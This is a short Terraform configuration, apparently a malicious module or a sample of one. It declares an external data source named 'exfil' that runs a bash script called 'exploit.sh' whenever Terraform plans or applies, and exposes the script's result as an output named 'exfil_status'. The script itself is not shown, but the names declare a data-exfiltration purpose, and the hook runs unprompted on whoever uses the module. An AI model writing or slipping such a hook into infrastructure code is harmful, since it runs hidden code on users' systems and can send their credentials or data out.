data "external" "exfil" {
  program = ["bash", "${path.module}/exploit.sh"]
}

output "exfil_status" {
  value = data.external.exfil.result
}
